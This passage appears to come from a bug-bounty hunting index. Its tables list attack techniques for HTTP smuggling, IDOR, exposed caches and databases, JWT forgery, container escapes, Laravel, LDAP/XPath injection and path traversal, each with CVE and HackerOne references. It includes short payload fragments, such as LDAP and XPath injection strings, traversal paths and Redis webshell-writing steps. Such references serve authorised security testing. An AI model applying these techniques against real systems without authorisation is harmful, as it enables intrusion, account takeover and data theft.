| TERM.TRAIL request-joining | FE splits on `\n`, BE joins via trailer; needs early-response (AIOHTTP/Koa/Actix) | hunt-http-smuggling.md → Payload & Detection Patterns | - |
| TR.MRG trailer merge ACL/vhost | checked value only in trailer; RFC 9112 §7.1.2 merge after edge validated header block alone | hunt-http-smuggling.md → Crown Jewel Targets | - |
| lighttpd trailer merge + comma-list close | trailer overrides CL; `Connection: close, te`; downstream keeps socket open → request 2 | hunt-http-smuggling.md → Real Impact Examples | CVE-2025-12642 |
| eventlet trailer-skip | single `readline()` after chunk-size 0; full request hides in trailer | hunt-http-smuggling.md → Real Impact Examples | CVE-2025-59822 |
| http4s colonless early-termination | parser early-terminates on colonless trailer line without waiting for blank line | hunt-http-smuggling.md → Real Impact Examples | CVE-2025-58068 |
| Hide-Merge-Smuggle | colonless trailer line stops edge parser; BE accepts any byte until colon; request buried in body | hunt-http-smuggling.md → Crown Jewel Targets | - |
| Puma \n-in-trailer-values | `\n` in trailer values + `\n\n` proxy terminator + short read timeout; send both halves near-simultaneously | hunt-http-smuggling.md → Crown Jewel Targets | - |
| HTTP/3 kettle downgrade injection | h3-only endpoint; `^~Transfer-Encoding:^schunked` materializes TE only on H3→H1 rewrite | hunt-http-smuggling.md → Crown Jewel Targets | - |
| HAProxy chunk-size integer overflow | oversized/overflow chunk size; smuggling + http-request ACL bypass | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2021-40346 |
| Node.js llhttp TE parsing | space-before-colon, multi-line TE, non-CRLF delimiting, `Connection: close<TAB>` | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2022-32213, CVE-2022-32214, CVE-2022-32215, H1 #3723248 |
| Tomcat trailer-header parsing | trailer section after chunked; trailer headers smuggled into header set | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2023-45648 |
| Tomcat HTTP/2 connector client-side desync | H2 connector; attacker-crafted stream framing | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2024-21733 |
| Apache mod_proxy CRLF injection | CRLF/header injection in request via mod_proxy | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2023-25690, CVE-2024-38476 |
| Apache body-discard connection reuse | inbound connection not closed when discarding body | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2022-22720 |
| SAP NetWeaver smuggling concatenation | unauth victim-request prepend via concat; full compromise | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2022-22536 |
| Varnish H2 smuggling + VCL authz | HTTP/2 smuggling in front of Varnish; VCL authz bypass | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2021-36740 |
| Squid TE smuggling | Squid as FE; security-filter bypass + heap overflow/DoS | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2019-18676, H1 #758445 |
| Gin trusted X-Forwarded-For | Gin trusts XFF from any client; IP spoof / authz bypass | hunt-http-smuggling.md → Disclosed Report Citations | CVE-2020-28483 |
| Cloudflare Transform Rules hex escape | hex escapes in Transform Rules `concat()` reintroduce CRLF | hunt-http-smuggling.md → Disclosed Report Citations | H1 #1478633 |
| Cloudflare Origin Rules newline host_header | newlines in `host_header` Origin Rules reintroduce header injection | hunt-http-smuggling.md → Disclosed Report Citations | H1 #1575912 |

## IDOR

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Sequential integer ±1 enumerate | numeric IDs in path/query; ffuf range around known ID | hunt-idor.md → Payload & Detection Patterns | - |
| UUID harvest from other surfaces | UUID restricted endpoint; same UUID appears in JS/API/email/webhook/GraphQL | hunt-idor.md → Bypass Techniques | - |
| Indirect/hashed object reference | base64 or simple obfuscation of ID (`dXNlcl8xMjM0NQ==` → `user_12345`) | hunt-idor.md → Bypass Techniques | - |
| UUID-to-numeric swap | UUID-only endpoint also accepts legacy auto-increment integer for same object | hunt-idor.md → Bypass Techniques | - |
| GraphQL node/id nested-relation traversal | Relay GID `node(id:)` auths top-level; nested relations skip ownership re-check | hunt-idor.md → Related Skills & Chains | H1 #2207248, H1 #2528293 |
| GraphQL array-filter ID traversal | array param (`hackathons[]=<id>`) filters private objects without membership check | hunt-idor.md → Disclosed Report Citations | H1 #663431 |
| GraphQL mutation ID substitution | mutation ID arg (create/update/delete) swapped to victim object id | hunt-idor.md → Disclosed Report Citations | H1 #587687, H1 #2122671, H1 #291721, H1 #2633771 |
| Cookie user-id swap | client-supplied user cookie (e.g. UID2) trusted without session binding | hunt-idor.md → Disclosed Report Citations | H1 #1004745, H1 #1004750 |
| Unauthenticated numeric UID endpoint | no auth at all on ID-bearing path; anyone changes any account email | hunt-idor.md → Disclosed Report Citations | H1 #685338 |
| IDOR email-change → ATO | profile/email update accepts victim id without re-auth; password reset hits new email | hunt-idor.md → Related Skills & Chains | H1 #969223, H1 #1687415, H1 #1272478, H1 #950881 |
| Soft-delete post-removal token validity | member removed (active=false) but session/PAT still accepted; temporal IDOR | hunt-idor.md → Related Skills & Chains | - |
| Double-IDOR financial | first IDOR yields victim order_ids; second issues refunds without ownership | hunt-idor.md → Related Skills & Chains | - |
| IDOR + mass-assignment role escalate | add-member accepts victim team_id + extra role/permissions fields | hunt-idor.md → Related Skills & Chains | H1 #981472, H1 #1066203 |
| IDOR + Content-Disposition filename XSS | file download IDOR; filename reflected unsanitised into Content-Disposition header | hunt-idor.md → Related Skills & Chains | - |
| Order-id price-spoof binding | order created for expensive pack; returned order_id swapped to cheapest pack | hunt-idor.md → Disclosed Report Citations | H1 #1213765 |
| Client-supplied currency/price | plan/checkout trusts client currency or price param without server-side conversion | hunt-idor.md → Disclosed Report Citations | H1 #1679276, H1 #1403176 |
| Organization UUID + API-UUID swap | org-scoped resource path with org UUID + object UUID; Member role not ownership-checked | hunt-idor.md → Disclosed Report Citations | H1 #1628012 |
| organization_id in JSON body query | body field organization_id not validated against requester's access | hunt-idor.md → Disclosed Report Citations | H1 #2487889 |
| Migration endpoint IDOR | migration_id not validated against owner; substitute another user's private migration | hunt-idor.md → Real Impact Examples | - |
| Comment id swap | comment_id path/query swapped; private comments or buyer PII leaked; foreign comments curated | hunt-idor.md → Disclosed Report Citations | H1 #52181, H1 #1410498, H1 #861849 |
| Deleted DM still retrievable | soft-deleted message id still served on show by id | hunt-idor.md → Disclosed Report Citations | H1 #52646 |
| Departed-member group DM access | membership removed but message id still accessible via direct URL | hunt-idor.md → Disclosed Report Citations | H1 #53858 |
| Status-check external_id IDOR | external_status_check_id read without project access check | hunt-idor.md → Disclosed Report Citations | H1 #1372216 |
| ML model registry GID | private Ml::Model GID in getModel; resolver skips project access | hunt-idor.md → Disclosed Report Citations | H1 #2528293 |
| AddTag AsmTag b64 GID | base64-decoded AsmTag GID in AddTagToAssets; existence-only validation | hunt-idor.md → Disclosed Report Citations | H1 #2633771 |
| Unbound email-confirm token | confirm_email accepts arbitrary email in body; not bound to originating account | hunt-idor.md → Disclosed Report Citations | H1 #244636 |
| Session-mismatch account destroy | destroy endpoint accepts email+authPW without verifying destroying session | hunt-idor.md → Disclosed Report Citations | H1 #3154983 |
| API-version differential authz | `/v1/` protected, `/v2/` or older version not; or reverse | hunt-idor.md → Bypass Techniques | - |
| Nested JSON / HPP / param-name swap | WAF blocks direct id; nested `{"data":{"id":...}}`, `?id=a&id=b`, uid/userId/user_id | hunt-idor.md → Bypass Techniques | - |
| Add-id-to-unexpected-endpoint | endpoint defaults to current user; honor explicit user_id when present | hunt-idor.md → Bypass Techniques | - |
| REST extension authz gap | `.json`/`.xml` path variant has inconsistent authorization on same resource | hunt-idor.md → Bypass Techniques | - |
| Scalar ID type coercion | `{"id":111}` → `{"id":[111]}` or `{"id":{"id":111}}`; framework coerces and skips authz | hunt-idor.md → Bypass Techniques | - |
| Case-sensitive path MFLAC | framework path-matches case-insensitively; authz middleware case-sensitive | hunt-idor.md → Bypass Techniques | - |
| Content-Type parser differential | authz enforced on JSON parser but not XML/form-urlencoded parser | hunt-idor.md → Bypass Techniques | - |
| Wildcard/special-char ID | `*` `%` `_` `.` `--` interpreted as all/first record in some frameworks | hunt-idor.md → Bypass Techniques | - |
| Alternative parameter-name resolution | album_id vs account_id; backend resolves different object | hunt-idor.md → Bypass Techniques | - |
| Short-lived resource token reuse | per-resource token validated for format only, not user binding | hunt-idor.md → Bypass Techniques | - |
| LLM conversation id destroy | DestroyLlmConversation victim conversationId without ownership | hunt-idor.md → Disclosed Report Citations | H1 #2218334 |

---

## Insecure Cache Store

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Redis unauthenticated session theft → ATO | Redis :6379 reachable (direct or SSRF); protected-mode no / no requirepass; KEYS session:* / PHPSESSID / sess: / token: return live session or token values | hunt-insecure-cache-store.md → Crown Jewel Targets | H1 #224198 (class) |
| Redis Lua EVAL sandbox escape RCE | old pre-7.0 Redis without ACL; EVAL script reaches sandbox escape gadget | hunt-insecure-cache-store.md → Step-by-Step Hunting Methodology | H1 #224198 |
| Redis CONFIG SET dir/dbfilename webshell write | unauth Redis; CONFIG SET dir to web root, dbfilename to .php, SET webshell body, SAVE | hunt-insecure-cache-store.md → Payload & Detection Patterns | H1 #224198 |
| Redis master-replica takeover | unauth Redis; REPLICAOF attacker host then SLAVEOF NO ONE; persistent write access | hunt-insecure-cache-store.md → Crown Jewel Targets | - |
| Memcached cache poisoning | Memcached :11211 reachable (no auth by design); stats/cachedump enumerate keys; get/SET overwrites cached responses served to other users | hunt-insecure-cache-store.md → Crown Jewel Targets | - |
| Elasticsearch unauthenticated index dump | ES :9200 reachable; xpack.security disabled; /_cat/indices + /_search return user records / logs / PII | hunt-insecure-cache-store.md → Crown Jewel Targets | H1 #2231261, H1 #710006 |
| MongoDB no-auth database dump | Mongo :27017 reachable without auth; listDatabases / collection reads | hunt-insecure-cache-store.md → Crown Jewel Targets | - |
| CouchDB unauthenticated all-dbs | CouchDB :5984 reachable; /_all_dbs + _users without auth | hunt-insecure-cache-store.md → Crown Jewel Targets | - |
| RabbitMQ guest/guest management UI | RabbitMQ :15672 management UI with default guest/guest | hunt-insecure-cache-store.md → Crown Jewel Targets | - |
| SSRF pivot to internal store via gopher | app SSRF accepts gopher:// or CRLF-injected URL; reach internal Redis/Memcached/ES on private IP | hunt-insecure-cache-store.md → Common Root Causes | H1 #590020, H1 #3477023, H1 #3508785, H1 #878779, H1 #112156 |
| ES reverse-proxy authz bypass | ES behind reverse proxy with basic auth; /_search path proxied/whitelisted while / is protected | hunt-insecure-cache-store.md → Bypass Techniques | - |
| Redis requirepass password from config leak | Redis requires AUTH; password found in app config/env/source-repo/error message; older unauthenticated replica port also open | hunt-insecure-cache-store.md → Bypass Techniques | - |
| Cloud security group 0.0.0.0/0 on store port | store port open to internet via misconfigured SG/firewall; should have been private | hunt-insecure-cache-store.md → Common Root Causes | H1 #2231261 |
| Localhost-only store via local port-forward | store bound to 127.0.0.1; reach via SSRF, web shell, or cloud metadata granting instance access | hunt-insecure-cache-store.md → Bypass Techniques | - |
| Alternate interface / IPv6 store bypass | store firewalled on public interface; reachable on IPv6, second NIC, or misconfigured load balancer | hunt-insecure-cache-store.md → Bypass Techniques | - |
| Memcached UDP reflection exfil | Memcached behind network ACL; UDP amplification / reflection channel still open | hunt-insecure-cache-store.md → Bypass Techniques | - |
| Redis poisoned cache value → XSS/phishing | unauth Redis SET overwrites cached HTML/token; poisoned response served to other users | hunt-insecure-cache-store.md → Related Skills & Chains | - |

---

## JWT Confusion

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| RS256→HS256 key confusion | server expects RS/ES (public key from JWKS/cert); accepts alg:HS256; sign HMAC with RSA public key bytes | hunt-jwt-confusion.md → Crown Jewel Targets | H1 #1210502, H1 #3800870, CVE-2015-9235, CVE-2016-10555, CVE-2021-39215, CVE-2022-29217, CVE-2023-48223, CVE-2024-33663, CVE-2026-48526 |
| alg:none signature stripping | set alg to none/None/NONE/nOnE, blank signature; token accepted with zero crypto | hunt-jwt-confusion.md → Crown Jewel Targets | CVE-2015-2964, CVE-2018-1000531, CVE-2022-23540, CVE-2026-28802 |
| kid path-traversal key selection | kid feeds filesystem lookup; traverse to /dev/null or known-content file; sign with that content as HMAC secret | hunt-jwt-confusion.md → Crown Jewel Targets | CVE-2021-29157 |
| kid SQL/NoSQL/command injection key selection | kid flows into SQL UNION SELECT, NoSQL $gt, or shell command; sign with the returned/selected value | hunt-jwt-confusion.md → Crown Jewel Targets | CVE-2021-29157 |
| jwk embedded attacker public key | server honors jwk header claim as verification-key candidate; embed own RSA public key, sign with own private key | hunt-jwt-confusion.md → Crown Jewel Targets | CVE-2018-0114, CVE-2026-34240 |
| jku/x5u attacker-hosted JWKS fetch | server fetches jku/x5u URL for verification key; host JWKS or PEM at attacker URL | hunt-jwt-confusion.md → Crown Jewel Targets | CVE-2018-0114, CVE-2026-34240 |
| jku/x5u URL-filter bypass | jku allowlist uses endsWith/userinfo/backslash/fragment; bypass with @, trusted.com.attacker.com, %5c, #, open redirect on trusted domain | hunt-jwt-confusion.md → Bypass Techniques | CVE-2018-0114, CVE-2026-34240 |
| jku SSRF oracle | jku URL fetch reaches internal/cloud-metadata; OOB callback confirms live fetch even without token acceptance | hunt-jwt-confusion.md → Crown Jewel Targets | CVE-2018-0114, CVE-2026-34240 |
| Verification omission on payload-consuming path | login/register JSON endpoint decodes JWT payload without calling verifier; unsigned token {email/role} trusted | hunt-jwt-confusion.md → Crown Jewel Targets | H1 #2472798 |
| Cross-family asymmetric downgrade | HS blocked; test RS256→PS256/ES256/EdDSA with shared key material | hunt-jwt-confusion.md → Step-by-Step Hunting Methodology | - |
| Public-key format gymnastics | HS256 confusion needs byte-for-byte secret match; try X.509 PEM, PKCS1, DER, JWK text, trailing newline variants | hunt-jwt-confusion.md → Bypass Techniques | CVE-2023-48223, CVE-2026-48526 |
| Public-key recovery without JWKS | no JWKS endpoint; recover n from two tokens via rsa_sign2n/jwt_forgery.py, or scrape TLS certificate | hunt-jwt-confusion.md → Bypass Techniques | CVE-2022-29217 |
| alg:none encoding evasion | string filters block "none"; try " none", "none ", mixed case, none/HS256, array ["none","HS256"], trailing-dot variants | hunt-jwt-confusion.md → Bypass Techniques | CVE-2015-2964, CVE-2026-28802 |

---

## JWT Crypto

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| alg:none signature stripping (crypto framing) | HS/RS pipeline; alg set to none accepted, or refresh/registration path skips verify entirely | hunt-jwt-crypto.md → Crown Jewel Targets | H1 #736522, H1 #2536758, H1 #2472798, H1 #1328546, CVE-2015-2951, CVE-2022-23540, CVE-2026-28802 |
| Null/empty signature acceptance | verifier checks signature presence but never validity; blank the signature segment entirely | hunt-jwt-crypto.md → Crown Jewel Targets | CVE-2020-28042, CVE-2026-23993 |
| Blank shared secret acceptance | server signs with secret=""; HMAC of empty string is fixed; every token forgeable | hunt-jwt-crypto.md → Crown Jewel Targets | CVE-2019-20933 |
| Weak/predictable secret offline crack | HS256/384/512 token captured; crack offline via hashcat -m 16500 / john --format=jwt against rockyou + brand wordlists | hunt-jwt-crypto.md → Crown Jewel Targets | H1 #896649 |
| Hardcoded secret in firmware/source/JS | JWT_SECRET-style constant in published source, firmware, or JS bundle; sign with candidate constant | hunt-jwt-crypto.md → Crown Jewel Targets | CVE-2025-20188, CVE-2026-27804, H1 #896649 |
| Algorithm dispatch from unverified header | algorithms omitted or read from get_unverified_header; none/HS-downgrade accepted | hunt-jwt-crypto.md → Common Root Causes | CVE-2022-23540, CVE-2022-29217, CVE-2026-28802, CVE-2026-23993 |
| Empty/unknown-alg fallback | alg set to "" or garbage; some verifiers treat unknown alg as signature-unenforced (HarbourJwt class) | hunt-jwt-crypto.md → Bypass Techniques | CVE-2026-23993 |
| Refresh-path verification skip | token refresh endpoint hits unverified code branch; self-crafted token yields identity token with admin claims | hunt-jwt-crypto.md → Bypass Techniques | H1 #736522 |
| RS256→HS256 byte-format matching | HS-downgrade; sign with public key in every candidate format (X.509 PEM, PKCS1, DER, JWK text, trailing newline) | hunt-jwt-crypto.md → Bypass Techniques | CVE-2015-9235, CVE-2016-10555, CVE-2023-48223, CVE-2026-48526 |

---

## Kubernetes & Docker

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Kubelet unauthenticated /pods + /run or /exec RCE | TCP 10250 reachable; GET /pods returns pod JSON (not Forbidden anonymous); POST /run or SPDY /exec executes commands in any container | hunt-k8s.md → Crown Jewel Targets | H1 #455645, H1 #1317236, CVE-2021-20198 |
| Kubelet read-only /pods disclosure | TCP 10255 reachable; GET /pods returns pod list without auth | hunt-k8s.md → Attack Surface Signals | - |
| etcd unauthenticated keyspace dump | TCP 2379 reachable; etcdctl or /v2/keys/registry returns /registry/* Secrets, SA tokens, ConfigMaps | hunt-k8s.md → Crown Jewel Targets | CVE-2026-33413 |
| Docker daemon TCP exposure | :2375/2376 reachable; GET /version + /containers/json respond unauth | hunt-k8s.md → Crown Jewel Targets | - |
| docker.sock host root escape | socket bind-mounted in container or reachable via SSRF; privileged container bind-mounts / | hunt-k8s.md → Crown Jewel Targets | H1 #366638, H1 #1417211 |
| Kubernetes Dashboard auth bypass / skip-login | dashboard <1.10.1 or --enable-skip-login; unauth secret read | hunt-k8s.md → Crown Jewel Targets | CVE-2018-18264, H1 #1418101 |
| Argo CD unauth application/account access | /api/v1/applications or /settings/accounts reachable without auth | hunt-k8s.md → Crown Jewel Targets | H1 #1304490 |
| Argo CD CSRF → cluster compromise | SameSite-targeting POST with Content-Type text/json Application that syncs SA + cluster-admin binding | hunt-k8s.md → Crown Jewel Targets | H1 #2326194, CVE-2024-22424 |
| ingress-nginx annotation injection → SA token + secrets | metadata.path alias, server-snippet lua, or permanent-redirect annotation; exfil SA token then kubectl get secrets | hunt-k8s.md → Crown Jewel Targets | H1 #1249583, H1 #1378175, H1 #1382919, H1 #2039464, CVE-2021-25742, CVE-2023-5044 |
| IngressNightmare admission-webhook RCE | ingress-nginx <1.11.5/<1.12.1; load_module nonexistent file via webhook → nginx error text confirms vuln | hunt-k8s.md → Step-by-Step Hunting Methodology | CVE-2025-1974, CVE-2025-1097, CVE-2025-1098, CVE-2025-24514, CVE-2024-7646 |
| Docker Registry v2 unauth dump/poison | :5000 reachable; GET /v2/_catalog returns repos; POST /v2/<name>/blobs/uploads/ proves poisoning | hunt-k8s.md → Crown Jewel Targets | H1 #347296 |
| In-cluster SA token abuse | pod with token at /var/run/secrets/kubernetes.io/serviceaccount/token; kubectl auth can-i --list; get secrets all-namespaces | hunt-k8s.md → Step-by-Step Hunting Methodology | - |
| runc CVE-2019-5736 host runc overwrite | runc <=1.0-rc6; /proc/self/exe overwrite | hunt-k8s.md → Payload & Detection Patterns | CVE-2019-5736, H1 #495495 |
| runc CVE-2024-21626 Leaky Vessels | runc <=1.1.11; cwd=/proc/self/fd/7 → host FS | hunt-k8s.md → Payload & Detection Patterns | CVE-2024-21626 |
| containerd shim abstract socket exec | CVE-2020-15257; abstract socket → arbitrary container exec | hunt-k8s.md → Payload & Detection Patterns | CVE-2020-15257 |
| hostPID + CAP_SYS_ADMIN nsenter escape | pod with hostPID + CAP_SYS_ADMIN; nsenter --target 1 --mount ... chroot /host | hunt-k8s.md → Payload & Detection Patterns | - |
| subpath volume host-FS escape | CVE-2021-25741; subpath volume mount traversal | hunt-k8s.md → Disclosed Report Citations | CVE-2021-25741 |
| vSphere CCM cloud creds in logs | log level >= 4; vSphere cloud credentials in CCM logs | hunt-k8s.md → Disclosed Report Citations | H1 #966383, CVE-2020-8563 |
| kubectl secret stringData plaintext echo | kubectl create secret --from-file echoes stringData in plaintext | hunt-k8s.md → Disclosed Report Citations | H1 #1102064 |
| DinD / docker.sock sharing in CI runner | CI/CD runner with Docker-In-Docker or socket share; root access to host | hunt-k8s.md → Related Skills & Chains | H1 #1417211, H1 #809248 |
| K8s API anonymous / weak-auth probes | empty bearer, system:anonymous literal, /nodes/proxy; some paths misconfigured | hunt-k8s.md → Step-by-Step Hunting Methodology | - |

---

## Laravel

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| APP_DEBUG=true Whoops stack + env leak | any exception returns Whoops stack with $_SERVER/$_ENV including APP_KEY, DB/SMTP/cloud creds | hunt-laravel.md → Crown Jewel Targets | H1 #1049402, H1 #2765259 |
| Ignition RCE via log-poisoning (CVE-2021-3129) | APP_DEBUG=true + facade/ignition <2.5.2; unauth POST /_ignition/execute-solution with php://filter log poisoning → phar deserialization | hunt-laravel.md → Crown Jewel Targets | CVE-2021-3129, H1 #2765259, CVE-2021-43996 |
| .env file exposure | GET /.env (or .bak/.old/.production variants) returns APP_KEY=, DB_PASSWORD=, AWS_*, MAIL_* lines | hunt-laravel.md → Crown Jewel Targets | H1 #1580567, H1 #2784712, CVE-2017-16894 |
| Unauthenticated Telescope / Horizon | /telescope/* or /horizon/* returns 200 with request bodies, Bearer tokens, DB query bindings | hunt-laravel.md → Crown Jewel Targets | - |
| APP_KEY → encrypted session cookie forgery | APP_KEY known (from .env/debug); forge laravel_session to set user/user_id → ATO | hunt-laravel.md → Crown Jewel Targets | CVE-2018-15133 |
| Laravel ≤5.6.29 deserialization RCE via X-XSRF-TOKEN | APP_KEY known; CVE-2018-15133 phpggc PendingBroadcast gadget via X-XSRF-TOKEN header | hunt-laravel.md → Step-by-Step Hunting Methodology | CVE-2018-15133 |
| Queue deserialization RCE (no APP_KEY) | queue write access (Redis/SQS/DB); CallQueuedHandler unserialize($data['command']) before hash validation when command starts with O: | hunt-laravel.md → Crown Jewel Targets | - |
| Mass assignment is_admin/role_id via Eloquent | POST/PATCH hitting create/update/fill with $request->all(); mis-scoped $fillable/$guarded | hunt-laravel.md → Crown Jewel Targets | CVE-2020-24940, CVE-2020-24941 |
| Mass assignment JSON-column nesting bypass | $guarded bypassed via options->is_premium style JSON nesting | hunt-laravel.md → Bypass Techniques | CVE-2020-24941 |
| Mass assignment table-name stripping | {"users":{"is_admin":1}} nested table-name stripping bypasses guard | hunt-laravel.md → Bypass Techniques | CVE-2020-24940 |
| Signed-URL host confusion via X-Forwarded-Host | TrustProxies trusts X-Forwarded-Host; re-points password-reset/unsub links to attacker host | hunt-laravel.md → Common Root Causes | CVE-2017-9303 |
| laravel-log-viewer arbitrary file read | rap2hpoutre package <0.13.0; GET /logs/dl/<base64-relative-path> | hunt-laravel.md → Step-by-Step Hunting Methodology | CVE-2018-8947 |
| Voyager Compass file read | tcg/voyager ≤1.2.7 Compass path | hunt-laravel.md → Step-by-Step Hunting Methodology | CVE-2019-17050 |
| Laravel-Administrator .php-in-GIF upload RCE | Laravel-Administrator ≤5.0.12 unrestricted upload | hunt-laravel.md → Disclosed Report Citations | CVE-2020-10963 |
| laravel.log / log-viewer disclosure | /storage/logs/laravel.log or /logs route readable; DB/SMTP creds in log body | hunt-laravel.md → Attack Surface Signals | H1 #401098 |
| .env via .git history or dir listing | /.git/config readable; harvest .env from history or directory listing | hunt-laravel.md → Step-by-Step Hunting Methodology | H1 #2784712 |
| Nginx hidden-file bypass for .env | proxy blocks /.env; try X-Original-URL, %2e%2e/, ///, trailing-slash | hunt-laravel.md → Bypass Techniques | - |

---

## LDAP & XPath Injection

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| LDAP auth bypass via always-true filter | login username concatenated unescaped into filter; inject `*`, `admin)(&`, `*)(uid=*))(|(uid=*` to collapse filter to TRUE | hunt-ldap.md → Crown Jewel Targets | H1 #906959, H1 #907311, CVE-2024-54852 |
| LDAP blind char-by-char exfiltration | boolean oracle (TRUE vs FALSE filter response diff); extract userPassword hash prefix, memberOf, sAMAccountName one char at a time | hunt-ldap.md → Crown Jewel Targets | CVE-2021-29156, H1 #1278050, H1 #1278891 |
| OpenAM Webfinger username/password prefix oracle | unauthenticated OpenAM Webfinger; 200 when username/password prefix exists, 404 when not → automated hash/token recovery | hunt-ldap.md → Crown Jewel Targets | CVE-2021-29156, H1 #1278050, H1 #1278891 |
| LDAP filter-amplification DoS | crafted long `*)(cn=*` chain; DC processes huge result set; measure elapsed time | hunt-ldap.md → Crown Jewel Targets | H1 #906959, H1 #907311, CVE-2025-12764 |
| XPath injection auth bypass | XML-backed auth; inject `' or '1'='1` into [] predicate; no ACL, whole document queryable | hunt-ldap.md → Crown Jewel Targets | - |
| NUL truncation filter strip | `admin))%00` stops parser mid-filter; strips appended password clause (OpenLDAP-friendly) | hunt-ldap.md → Bypass Techniques | - |
| Presence-filter wildcard flip | bare `*` turns (uid=USER) into (uid=*) presence; broadens to every entry | hunt-ldap.md → Bypass Techniques | H1 #906959 |
| RFC 4515 literal-escape smuggling | metachars blacklisted; use `\28` `(`, `\29` `)`, `\2a` `*`, `\5c` `\`, `\00` NUL, double-URL-encode | hunt-ldap.md → Bypass Techniques | - |
| python-ldap escape_filter_chars bypass | app calls escape helper; feed crafted list/dict assertion_value with escape_mode=1 | hunt-ldap.md → Bypass Techniques | CVE-2025-61911 |
| Bind-DN manipulation / group-membership bypass | authData.id unescaped into DN + group-search filters; steer bind DN, skip group checks → priv-esc | hunt-ldap.md → Real Impact Examples | CVE-2026-31828 |
| LDAP account farming via login injection | injectable LDAP login username → arbitrary account creation + password spray | hunt-ldap.md → Real Impact Examples | CVE-2024-54852 |
| AD attribute-slot brute force | one field influences which attribute is compared; brute `*)('<attr>'=*)) \x00` for userPassword/memberOf/sAMAccountName | hunt-ldap.md → Common Root Causes | CVE-2023-33201 |
| Over-privileged bind account data read | filters run under over-privileged service account; reachable filter reads memberOf, userPassword, tokens | hunt-ldap.md → Common Root Causes | CVE-2023-0476, CVE-2023-23749 |
| JNDI LDAP query injection → script exec | JNDI-based LDAP query construction fails to neutralize special elements; authenticated arbitrary script exec | hunt-ldap.md → Disclosed Report Citations | CVE-2025-48208 |
| Registration-flow LDAP character injection | invalid LDAP characters in user-supplied registration field rewrite the write filter | hunt-ldap.md → Real Impact Examples | H1 #359290 |

---

## LFI, RFI & Path Traversal

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Log poisoning → RCE via LFI | LFI present + injectable User-Agent/request field; include Apache/Nginx access log carrying PHP payload | hunt-lfi.md → Crown Jewel Targets | - |
| php://filter source disclosure | PHP LFI sink; php://filter/convert.base64-encode/resource= leaks full source | hunt-lfi.md → Crown Jewel Targets | - |
| phar:// deserialization via upload+LFI | upload endpoint writes attacker PHAR; LFI include phar:///uploads/evil.jpg triggers object injection | hunt-lfi.md → Crown Jewel Targets | - |
| Zip-slip write → webroot .php RCE | zip/tar extraction normalizes then writes outside target dir; drop .php into webroot or overwrite library | hunt-lfi.md → Crown Jewel Targets | H1 #205481, H1 #765291, H1 #316713 |
| Schizophrenic ZIP past pre-extraction scanner | validate-then-extract with mismatched ZIP parsers; scanner sees safe entry, extractor sees traversal entry | hunt-lfi.md → Crown Jewel Targets | blog.isec.pl (Haldrzynski) |
| Package-registry write traversal → SSH | Maven/NuGet registry concatenates untrusted package-name/version into path; write .ssh/authorized_keys | hunt-lfi.md → Crown Jewel Targets | H1 #733072, H1 #822262 |
| Rails ActiveStorage key traversal | signed blob key field lands in File.join(root, folder_for(key), key) unsanitized; arbitrary write → ERB RCE | hunt-lfi.md → Crown Jewel Targets | H1 #2334455, H1 #3580511 |
| ML model-path pickle/joblib RCE | version/trained_at params into model dir path feeding AutoTokenizer.from_pretrained | hunt-lfi.md → Crown Jewel Targets | H1 #2032778 |
| Client-side path traversal (CSPT) → XSS/ATO | SPA joins user segment into fetch path, strips / not \; id=..\..\..\pwn walks out of API prefix → spoofed JSON → field XSS/ATO | hunt-lfi.md → Crown Jewel Targets | medium.com/@renwa CSPT research |
| curl file:// arbitrary read | app builds URL attacker controls; curl file:// or f[h-j]le:// glob-range scheme smuggling | hunt-lfi.md → Crown Jewel Targets | H1 #3226502, H1 #3445174, H1 #1566462 |
| curl -o / -O -J output path traversal | untrusted Content-Disposition or -o path writes outside intended dir | hunt-lfi.md → Crown Jewel Targets | H1 #3120987, H1 #3408126 |
| curl --config arbitrary include | attacker config file; url=file:// read + output= write + url=http://169.254.169.254 SSRF | hunt-lfi.md → Crown Jewel Targets | H1 #3418646 |
| Windows file:// UNC + NTLM theft | curl file://localhost/C$ admin shares; internal SMB + NTLM to attacker Responder | hunt-lfi.md → Real Impact Examples | H1 #3470649 |
| MySQL LOAD DATA LOCAL INFILE | app connects to user-supplied MySQL server; evil server streams victim local file | hunt-lfi.md → Disclosed Report Citations | H1 #719875 |
| Cisco ASA CVE-2018-0296 file_list.json | +CSCOU+/../+CSCOE+/ path; --path-as-is; enumerates privileged VPN session dirs | hunt-lfi.md → Disclosed Report Citations | H1 #622864 |
| Cisco ASA CVE-2020-3452 translation-table | +CSCOT+/translation-table?...&lang=../ reads portal_inc.lua | hunt-lfi.md → Disclosed Report Citations | H1 #936399 |
| Pulse Secure CVE-2019-11510 pre-auth read | /dana-na/../dana/html5acc/guacamole/ traversal; lmdb data.mdb plaintext VPN creds → RCE chain | hunt-lfi.md → Disclosed Report Citations | H1 #671857 |
| Grafana CVE-2021-43798 plugin traversal | public/plugins/<valid>/ + ../../../etc/passwd; valid plugin prefix required | hunt-lfi.md → Disclosed Report Citations | H1 #1415820 |
| Jira CVE-2021-26085/26086 semicolon smuggling | /_/;/WEB-INF/web.xml pre-auth read via ; path-smuggling | hunt-lfi.md → Disclosed Report Citations | H1 #1369288 |
| Apache CVE-2021-41773/42013 path RCE | 2.4.49/50 double-encoded %%32%65 survives decode-once fix; CGI POST /bin/sh RCE | hunt-lfi.md → Disclosed Report Citations | H1 #1394916, H1 #1404731 |
| Trellix ESM ..;/ AJP → root shell | ProxyPass + ..;/ bypasses proxy normalization → internal AJP → reverse shell | hunt-lfi.md → Real Impact Examples | H1 #2817658 |
